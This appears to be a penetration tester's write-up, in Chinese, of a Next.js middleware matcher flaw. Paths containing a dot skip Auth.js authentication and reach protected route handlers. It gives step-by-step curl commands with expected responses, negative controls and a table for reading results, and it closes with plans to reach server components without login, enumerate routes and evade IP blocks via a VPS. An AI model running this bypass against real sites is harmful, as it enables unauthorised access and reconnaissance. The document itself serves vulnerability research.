# Next.js middleware matcher「含点号路径豁免」→ 受保护动态页免鉴权触达

## 0. 结论先行（影响边界）

- **成立**：middleware 对「非 /api 且路径含点号」的请求不执行，匿名请求直接进入受保护页面的服务端 handler。
- **不成立/未取得**：在本目标上，进入 handler 后因鉴权/查无记录走 `notFound()`，返回带 `__next_error__` + digest 的 404 错误页，**无任何业务字段**。属"鉴权覆盖缺口 + 受保护路由存在性 oracle"，不是 IDOR、不是数据泄露、不是越权读写。
- 真实价值：为后续「页面服务端组件（RSC / on-demand fetch）鉴权缺失」类漏洞提供**免登录触达通道**；以及快速枚举受保护动态路由是否存在。

## 1. 前置条件

1. 目标是 Next.js + Auth.js / next-auth：
   - 未登录访问受保护页返回 `307` + `location: /api/auth/signin?callbackUrl=...`
   - 错误页带 `id="__next_error__"` 与 `digest`
2. middleware matcher 为"排除静态资源"写法（含点号即跳过），常见形态：
   ```js
   export const config = { matcher: ['/((?!api|_next/static|_next/image|.*\\..*).*)'] }
   ```
   该正则把 `.*\..*`（含点）整体排除，等于把**所有**带点号的非 /api 路径踢出鉴权，而不仅是静态文件。
3. 出口 IP 必须能过源站前置（本案本机真实 IP 被源站 nginx 403，需换一个干净的 VPS 出口）。
4. curl 必须 `--path-as-is --noproxy '*'`；有代理会先做路径归一化。

## 2. 四步复现

设 `UA` 为正常浏览器 UA，`HOST` 为目标域名。

### 2.1 基线：受保护页确实被统一 307

```bash
curl -sS -o /dev/null -D- --path-as-is --noproxy '*' -A "$UA" \
  https://$HOST/customers
```

期望：

```
HTTP/2 307
location: /api/auth/signin?callbackUrl=%2Fcustomers
```

### 2.2 带点号打同一动态路由

```bash
curl -sS -o customers.html -D- --path-as-is --noproxy '*' -A "$UA" \
  https://$HOST/customers/zzq.json
head -c 120 customers.html
```

期望：

```
HTTP/2 404
content-type: text/html
<!DOCTYPE html><html id="__next_error__">
```

实测体积约 172248B，body 内可 grep 到 `digest`。

点号后缀不唯一，`.json` / `.png` / `.css` / `.txt` 等都可触发豁免；关键是"非 /api + 含点"。

### 2.3 第二个受保护动态路由

```bash
curl -sS -o withdrawals.html -D- --path-as-is --noproxy '*' -A "$UA" \
  https://$HOST/money/withdrawals/zzq.json
```

期望：`404` + `__next_error__`（实测 171903B）。

### 2.4 阴性对照（必做，否则必误报）

```bash
# A) 点号豁免存在，但没有对应动态路由 → 只有普通 Next 404 页，无 __next_error__
curl -sS -o plain.html -D- --path-as-is --noproxy '*' -A "$UA" https://$HOST/zzq.png

# B) /api 前缀不受点号豁免，仍被中间件覆盖
curl -sS -o /dev/null -D- --path-as-is --noproxy '*' -A "$UA" https://$HOST/api/users/search.json
```

- A 期望 `404` + `<!DOCTYPE html><html lang="en">…`（普通 404，约 170271B，**无** `__next_error__`）
- B 期望 `307` + `location: /api/auth/signin?callbackUrl=%2Fapi%2Fusers%2Fsearch.json`

## 3. 判据表

| 观测 | 含义 |
|---|---|
| 307 → signin（无点号） | 中间件鉴权门正常工作（基线） |
| 404 + `<html id="__next_error__">` + digest（带点号） | **中间件被跳过，已进入受保护动态路由 handler**，并在渲染数据前 notFound |
| 404 + 普通 `<html lang="en">`（带点号但路由不存在） | 只是静态 404，不能证明路由存在 |
| 307（带点号且 /api/…） | /api 不享豁免，豁免范围仅限非 /api |

补充判据：对 `已存在的 uid` 与 `明显不存在的 uid` 的带点请求响应**逐字节同构**（体积、digest 结构一致、无业务字段）⇒ 停在统一 notFound 分支，**判定为无数据**。若两者出现字段差异或 200 JSON/HTML 含业务数据，才升级为数据泄露候选。

## 4. 常见失败原因

1. **漏 `--path-as-is`**：curl/代理把 `/customers/zzq.json` 归一化、或把点号段折叠，回到 307，被误判为"不存在漏洞"。
2. **出口 IP 被源站拒**：nginx 直接 403 / 空包，换 VPS 出口重试，而不是调 payload。
3. **目标是 Pages Router**：`pages/_middleware` 或未配 matcher，没有 307 基线，本手法不适用。
4. **点在 /api 之后**：`/api/x.json` 始终被覆盖，豁免只对非 /api 生效。
5. **把 404 当命中**：只有出现 `__next_error__` + digest 才能证明进了动态路由 handler。

## 5. 后续利用链

- 把该通道作为页面级 Server Component / Server Action、on-demand fetch 的免登录入口，逐个测试"页面本身不做 auth"的数据读取。
- 用三态（307 / 404-plain / 404-__next_error__）做受保护动态路由的存在性 oracle，再决定往哪些路由投入。